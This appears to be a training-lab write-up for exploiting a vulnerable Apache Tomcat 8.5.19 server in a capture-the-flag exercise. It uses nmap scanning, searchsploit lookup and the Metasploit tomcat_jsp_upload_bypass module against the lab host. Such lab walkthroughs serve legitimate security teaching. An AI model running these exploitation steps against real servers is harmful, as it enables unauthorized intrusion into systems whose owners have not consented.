# Windows: Java Web Server

## Lab Environment

In this lab environment, you will be provided with GUI access to a Kali machine. The target machine running a vulnerable java web server will be accessible at **demo.ine.local**.

Your task is to fingerprint the application using the tools available on the Kali machine and then exploit the application using the appropriate Metasploit module.

**Objective:** Exploit the application and retrieve the flag!

## Tools

The best tools for this lab are:

* Nmap
* Metasploit Framework
* Firefox

## Writeup

```sh
nmap -sSVC demo.ine.local
```

<figure><img src="../../../../.gitbook/assets/image (71).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../../.gitbook/assets/image (72).png" alt=""><figcaption></figcaption></figure>

```sh
searchsploit Apache Tomcat 8.5.19
```

<figure><img src="../../../../.gitbook/assets/image (73).png" alt=""><figcaption></figcaption></figure>

```sh
msfconsole
search JSP Upload Bypass
```

<figure><img src="../../../../.gitbook/assets/image (74).png" alt=""><figcaption></figcaption></figure>

```sh
use exploit/multi/http/tomcat_jsp_upload_bypass
set rhosts demo.ine.local
run
```

<figure><img src="../../../../.gitbook/assets/image (75).png" alt=""><figcaption></figcaption></figure>
